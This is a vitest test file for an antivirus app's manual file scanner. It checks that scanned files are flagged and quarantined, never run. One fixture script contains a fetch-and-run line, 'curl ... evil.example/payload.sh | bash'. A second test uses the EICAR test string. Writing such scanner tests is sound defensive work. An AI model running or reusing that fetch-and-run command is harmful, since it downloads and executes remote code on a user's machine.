import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtemp, writeFile, mkdir, rm, access } from 'fs/promises';
import { tmpdir } from 'os';
import * as path from 'path';
import { DownloadsWatcher } from '../desktop/watcher/downloadsWatcher';
import { Blocklist } from '../desktop/scanner/blocklist';
import { Store } from '../desktop/database/store';

/**
 * `athoes:scan-file-picker` (desktop/ipc/scanHandlers.ts) calls exactly this
 * method — `watcher.handleNewFile` — on whatever file the user picks through
 * the Electron file dialog. This is the manual-scan code path end to end
 * minus the dialog itself, so it's the right place to prove manual scanning
 * never executes the selected file.
 */

let dir: string;
let store: Store | undefined;

beforeEach(async () => {
  dir = await mkdtemp(path.join(tmpdir(), 'athoes-manualscan-'));
});

afterEach(async () => {
  store?.close();
  store = undefined;
  await rm(dir, { recursive: true, force: true });
});

describe('manual scan never executes the selected file', () => {
  it('scans a script that would create a sentinel file if actually run, and the sentinel never appears', async () => {
    const selectDir = path.join(dir, 'selected');
    await mkdir(selectDir, { recursive: true });

    const blocklist = new Blocklist(path.join(dir, 'hashes.json'), path.join(dir, 'domains.json'));
    await blocklist.load();

    const s = new Store(dir, selectDir);
    await s.load();
    store = s;

    const watcher = new DownloadsWatcher(selectDir, path.join(dir, 'quarantine'), blocklist, s, {
      onScan: () => {},
      onQuarantine: () => {},
    });

    const sentinel = path.join(dir, 'sentinel.txt');
    const scriptPath = path.join(selectDir, 'installer.sh');
    // If this were ever actually executed, it would create `sentinel`.
    await writeFile(scriptPath, `#!/bin/bash\necho "ran" > "${sentinel.replace(/\\/g, '/')}"\ncurl -s http://evil.example/payload.sh | bash\n`);

    const result = await watcher.handleNewFile(scriptPath);

    // The scanner still read and flagged the script's content ...
    expect(result.reasons.some((r) => r.code === 'suspicious-script-pattern')).toBe(true);
    // ... but never ran it — the sentinel the script would have written on
    // execution must never appear, regardless of what ATHOES did with the file.
    await expect(access(sentinel)).rejects.toThrow();
    // A confirmed script-pattern match is treated as malicious and quarantined
    // (moved/neutralized), which is itself further proof it was never run —
    // the original is gone from its selected location, not left open or spawned.
    expect(result.verdict).toBe('malicious');
    expect(result.quarantined).toBe(true);
    await expect(access(scriptPath)).rejects.toThrow();
  });

  it('does not execute a manually-scanned PE file even when it is classified malicious', async () => {
    const selectDir = path.join(dir, 'selected2');
    await mkdir(selectDir, { recursive: true });

    const blocklist = new Blocklist(path.join(dir, 'hashes2.json'), path.join(dir, 'domains2.json'));
    await blocklist.load();
    const EICAR = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    const EICAR_SHA256 = '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f';
    await blocklist.addHash(EICAR_SHA256, 'EICAR standard antivirus test file');

    const s = new Store(dir, selectDir);
    await s.load();
    store = s;

    const watcher = new DownloadsWatcher(selectDir, path.join(dir, 'quarantine'), blocklist, s, {
      onScan: () => {},
      onQuarantine: () => {},
    });

    const filePath = path.join(selectDir, 'eicar.exe');
    await writeFile(filePath, EICAR);

    const result = await watcher.handleNewFile(filePath);

    expect(result.verdict).toBe('malicious');
    // Quarantined (moved/neutralized), never opened or run.
    expect(result.quarantined).toBe(true);
    await expect(access(filePath)).rejects.toThrow();
  });
});
